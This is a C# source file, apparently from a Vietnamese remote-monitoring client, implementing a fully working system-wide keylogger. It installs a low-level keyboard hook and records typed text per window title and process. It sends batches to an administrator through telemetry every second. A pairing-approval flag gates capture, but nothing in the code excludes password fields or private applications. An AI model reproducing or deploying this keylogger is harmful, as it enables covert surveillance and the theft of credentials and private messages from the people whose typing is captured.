using System.Diagnostics;
using System.Runtime.InteropServices;
using System.Text;
using GiamSatTuXa.DungChung.MoHinh;

namespace GiamSatTuXa.MayKhach.Collectors;

/// <summary>
/// THU THẬP NỘI DUNG GÕ PHÍM (KEYLOG).
/// Cài WH_KEYBOARD_LL, dịch mã phím thành ký tự bằng ToUnicodeEx theo layout bàn phím
/// của cửa sổ đang focus, gom chữ theo từng cửa sổ/ứng dụng rồi đẩy vào telemetry.
/// Bộ đệm chỉ giữ trong RAM; dữ liệu rời máy theo gói telemetry định kỳ.
/// </summary>
public sealed class KeylogCollector : ITelemetryCollector, IDisutableBoSung, IDisposable
{
    private const int WhKeyboardLl = 13;
    private const int WmKeyDown = 0x0100;
    private const int WmSysKeyDown = 0x0104;
    private const int WmQuit = 0x0012;
    private const uint LlkhfInjected = 0x10;

    private const int VkBack = 0x08;
    private const int VkTab = 0x09;
    private const int VkReturn = 0x0D;
    private const int VkShift = 0x10;
    private const int VkControl = 0x11;
    private const int VkMenu = 0x12;
    private const int VkCapital = 0x14;
    private const int VkEscape = 0x1B;
    private const int VkLWin = 0x5B;
    private const int VkRWin = 0x5C;
    private const int VkLShift = 0xA0;
    private const int VkRShift = 0xA1;
    private const int VkLControl = 0xA2;
    private const int VkRControl = 0xA3;
    private const int VkLMenu = 0xA4;
    private const int VkRMenu = 0xA5;

    private const int DoDaiBoDemToiDa = 4000;
    private const int SoDoanToiDaMoiGoi = 40;
    private const int SoDoanChoToiDa = 200;

    private readonly object _khoa = new();
    private readonly StringBuilder _boDem = new();
    private readonly List<KeylogEntrySample> _choGui = new();
    private readonly HookProc _banPhimCallback;

    private IntPtr _banPhimHook;
    private IntPtr _hwnd;
    private IntPtr _layout;
    private Thread? _luong;
    private uint _maLuong;
    private string _tieuDe = "—";
    private string _tienTrinh = "—";
    private int _soPhim;
    private bool _dangChay;
    private bool _daHuy;
    private bool _choPhepGhi;

    public KeylogCollector()
    {
        _banPhimCallback = XuLyBanPhim;
    }

    public string Ten => "Nhật ký bàn phím";

    /// <summary>
    /// Chốt đoạn gõ mỗi giây để Quản trị thấy nội dung gần như tức thời;
    /// trước đây 5 giây nên phải chờ khá lâu mới hiện.
    /// </summary>
    public TimeSpan ChuKy => TimeSpan.FromSeconds(1);

    /// <summary>Báo cho luồng gửi telemetry biết vừa có đoạn gõ mới để gửi ngay, không chờ hết nhịp.</summary>
    public event EventHandler? CoDoanMoi;

    public void BatDau()
    {
        if (_dangChay)
        {
            return;
        }

        _dangChay = true;
        _luong = new Thread(VongHook)
        {
            IsBackground = true,
            Name = "KeylogCollector"
        };
        _luong.Start();
    }

    public Task CollectAsync(CapNhatTelemetry capNhat, CancellationToken huyBo = default)
    {
        List<KeylogEntrySample> lo;
        lock (_khoa)
        {
            if (!_choPhepGhi)
            {
                _choGui.Clear();
                return Task.CompletedTask;
            }

            HoanTatDoan();
            if (_choGui.Count == 0)
            {
                return Task.CompletedTask;
            }

            lo = new List<KeylogEntrySample>(_choGui);
            _choGui.Clear();
        }

        if (lo.Count > SoDoanToiDaMoiGoi)
        {
            // Gộp các đoạn cũ vào đoạn đầu còn giữ để không mất chữ khi gõ nhanh.
            int cat = lo.Count - (SoDoanToiDaMoiGoi - 1);
            KeylogEntrySample dau = lo[cat];
            string gop = string.Join(" ", lo.Take(cat).Select(t => t.Text));
            dau.Text = (gop + " " + dau.Text).Trim();
            dau.KeyCount += lo.Take(cat).Sum(t => t.KeyCount);
            lo = lo.Skip(cat).ToList();
        }

        capNhat(data => data.Keylogs.AddRange(lo));
        CoDoanMoi?.Invoke(this, EventArgs.Empty);
        return Task.CompletedTask;
    }

    public void Dung() => Dispose();

    public void Dispose()
    {
        if (_daHuy)
        {
            return;
        }

        _daHuy = true;
        if (_maLuong != 0)
        {
            PostThreadMessage(_maLuong, WmQuit, IntPtr.Zero, IntPtr.Zero);
        }

        if (_banPhimHook != IntPtr.Zero)
        {
            UnhookWindowsHookEx(_banPhimHook);
        }
    }

    private void VongHook()
    {
        _maLuong = GetCurrentThreadId();
        IntPtr module = GetModuleHandle(null);
        _banPhimHook = SetWindowsHookEx(WhKeyboardLl, _banPhimCallback, module, 0);

        var thongDiep = new Msg();
        while (!_daHuy && GetMessage(out thongDiep, IntPtr.Zero, 0, 0) > 0)
        {
            // Message loop giữ hook low-level sống; nội dung message bị bỏ qua.
        }

        Dispose();
    }

    private IntPtr XuLyBanPhim(int nCode, IntPtr wParam, IntPtr lParam)
    {
        if (nCode >= 0 && (wParam == (IntPtr)WmKeyDown || wParam == (IntPtr)WmSysKeyDown))
        {
            var thongTin = Marshal.PtrToStructure<KBDLLHOOKSTRUCT>(lParam);
            if ((thongTin.flags & LlkhfInjected) == 0)
            {
                try
                {
                    GhiPhim(thongTin.vkCode, thongTin.scanCode);
                }
                catch (Exception)
                {
                    // Không để lỗi dịch phím làm chết hook.
                }
            }
        }

        return CallNextHookEx(IntPtr.Zero, nCode, wParam, lParam);
    }

    /// <summary>
    /// Cho phép/chặn ghi nội dung gõ. Khi chặn (chưa được duyệt ghép nối hoặc vừa bị
    /// thu hồi), nội dung trong bộ đệm và hàng chờ bị xóa ngay để không lọt dữ liệu cũ.
    /// </summary>
    public void DatChoPhepGhi(bool choPhep)
    {
        lock (_khoa)
        {
            _choPhepGhi = choPhep;
            if (!choPhep)
            {
                _boDem.Clear();
                _soPhim = 0;
                _choGui.Clear();
            }
        }
    }

    private void GhiPhim(uint maPhim, uint maQuet)
    {
        lock (_khoa)
        {
            if (!_choPhepGhi)
            {
                return;
            }
        }

        IntPtr hwnd = GetForegroundWindow();
        lock (_khoa)
        {
            if (hwnd != _hwnd)
            {
                HoanTatDoan();
                _hwnd = hwnd;
                _tieuDe = LayTieuDe(hwnd);
                _tienTrinh = LayTienTrinh(hwnd);
                _layout = LayLayout(hwnd);
            }

            if (maPhim == VkBack)
            {
                if (_boDem.Length >= 2 && _boDem[^1] == '\n' && _boDem[^2] == '\r')
                {
                    _boDem.Length -= 2;
                }
                else if (_boDem.Length > 0)
                {
                    _boDem.Length--;
                }

                return;
            }

            if (LaPhimDieuKhien((int)maPhim))
            {
                return;
            }

            string kyTu = DichKyTu(maPhim, maQuet, _layout);
            if (kyTu.Length == 0)
            {
                return;
            }

            _boDem.Append(kyTu);
            _soPhim++;
            if (_boDem.Length >= DoDaiBoDemToiDa)
            {
                HoanTatDoan();
            }
        }
    }

    /// <summary>Đóng đoạn hiện tại thành một bản ghi. Phải gọi trong lock.</summary>
    private void HoanTatDoan()
    {
        if (_boDem.Length == 0)
        {
            return;
        }

        if (_choGui.Count >= SoDoanChoToiDa)
        {
            _choGui.RemoveAt(0);
        }

        _choGui.Add(new KeylogEntrySample
        {
            CapturedAt = DateTime.Now,
            WindowTitle = _tieuDe,
            ProcessName = _tienTrinh,
            Text = _boDem.ToString(),
            KeyCount = _soPhim
        });

        _boDem.Clear();
        _soPhim = 0;
    }

    private static bool LaPhimDieuKhien(int maPhim) =>
        maPhim is VkShift or VkControl or VkMenu or VkCapital or VkLWin or VkRWin
            or VkLShift or VkRShift or VkLControl or VkRControl or VkLMenu or VkRMenu
            or 0x5D or 0x5F or 0x90 or 0x91;

    private static string DichKyTu(uint maPhim, uint maQuet, IntPtr layout)
    {
        switch (maPhim)
        {
            case VkReturn:
                return Environment.NewLine;
            case VkTab:
                return "\t";
            case VkEscape:
                return string.Empty;
        }

        // Bỏ qua tổ hợp Ctrl/Alt để không ghi ký tự điều khiển từ phím tắt.
        if ((GetAsyncKeyState(VkControl) & 0x8000) != 0 ||
            (GetAsyncKeyState(VkMenu) & 0x8000) != 0)
        {
            return string.Empty;
        }

        var trangThai = new byte[256];
        if ((GetAsyncKeyState(VkShift) & 0x8000) != 0)
        {
            trangThai[VkShift] = 0x80;
        }

        if ((GetAsyncKeyState(VkCapital) & 1) != 0)
        {
            trangThai[VkCapital] = 0x01;
        }

        var boDem = new StringBuilder(8);
        int soKyTu = ToUnicodeEx(maPhim, maQuet, trangThai, boDem, boDem.Capacity, 0, layout);
        if (soKyTu == -1)
        {
            // Phím chết: gọi lại để xoá trạng thái chết khỏi layout.
            ToUnicodeEx(maPhim, maQuet, trangThai, boDem, boDem.Capacity, 0, layout);
            return string.Empty;
        }

        return soKyTu > 0
            ? boDem.ToString(0, Math.Min(soKyTu, boDem.Length))
            : string.Empty;
    }

    private static IntPtr LayLayout(IntPtr hwnd)
    {
        if (hwnd == IntPtr.Zero)
        {
            return GetKeyboardLayout(0);
        }

        uint luong = GetWindowThreadProcessId(hwnd, out _);
        return GetKeyboardLayout(luong);
    }

    private static string LayTieuDe(IntPtr hwnd)
    {
        if (hwnd == IntPtr.Zero)
        {
            return "—";
        }

        var boDem = new StringBuilder(512);
        GetWindowText(hwnd, boDem, boDem.Capacity);
        return boDem.Length > 0 ? boDem.ToString() : "—";
    }

    private static string LayTienTrinh(IntPtr hwnd)
    {
        try
        {
            GetWindowThreadProcessId(hwnd, out uint pid);
            if (pid == 0)
            {
                return "—";
            }

            using Process tienTrinh = Process.GetProcessById((int)pid);
            return tienTrinh.ProcessName + ".exe";
        }
        catch (Exception)
        {
            return "—";
        }
    }

    private delegate IntPtr HookProc(int nCode, IntPtr wParam, IntPtr lParam);

    [StructLayout(LayoutKind.Sequential)]
    private struct KBDLLHOOKSTRUCT
    {
        public uint vkCode;
        public uint scanCode;
        public uint flags;
        public uint time;
        public UIntPtr dwExtraInfo;
    }

    [StructLayout(LayoutKind.Sequential)]
    private struct Msg
    {
        public IntPtr Hwnd;
        public uint Message;
        public IntPtr WParam;
        public IntPtr LParam;
        public uint Time;
        public Point Pt;
        public uint LPrivate;
    }

    [StructLayout(LayoutKind.Sequential)]
    private struct Point
    {
        public int X;
        public int Y;
    }

    [DllImport("user32.dll", SetLastError = true)]
    private static extern IntPtr SetWindowsHookEx(int idHook, HookProc callback, IntPtr hMod, uint threadId);

    [DllImport("user32.dll", SetLastError = true)]
    private static extern bool UnhookWindowsHookEx(IntPtr hook);

    [DllImport("user32.dll")]
    private static extern IntPtr CallNextHookEx(IntPtr hook, int nCode, IntPtr wParam, IntPtr lParam);

    [DllImport("user32.dll")]
    private static extern IntPtr GetForegroundWindow();

    [DllImport("user32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    private static extern int GetWindowText(IntPtr hWnd, StringBuilder lpString, int nMaxCount);

    [DllImport("user32.dll", SetLastError = true)]
    private static extern uint GetWindowThreadProcessId(IntPtr hWnd, out uint lpdwProcessId);

    [DllImport("user32.dll")]
    private static extern short GetAsyncKeyState(int vKey);

    [DllImport("user32.dll")]
    private static extern IntPtr GetKeyboardLayout(uint idThread);

    [DllImport("user32.dll")]
    private static extern int ToUnicodeEx(
        uint wVirtKey,
        uint wScanCode,
        byte[] lpKeyState,
        [Out] StringBuilder pwszBuff,
        int cchBuff,
        uint wFlags,
        IntPtr dwhkl);

    [DllImport("kernel32.dll", CharSet = CharSet.Auto)]
    private static extern IntPtr GetModuleHandle(string? moduleName);

    [DllImport("kernel32.dll")]
    private static extern uint GetCurrentThreadId();

    [DllImport("user32.dll", SetLastError = true)]
    private static extern int GetMessage(out Msg msg, IntPtr hwnd, uint min, uint max);

    [DllImport("user32.dll", SetLastError = true)]
    private static extern bool PostThreadMessage(uint threadId, uint msg, IntPtr wParam, IntPtr lParam);
}
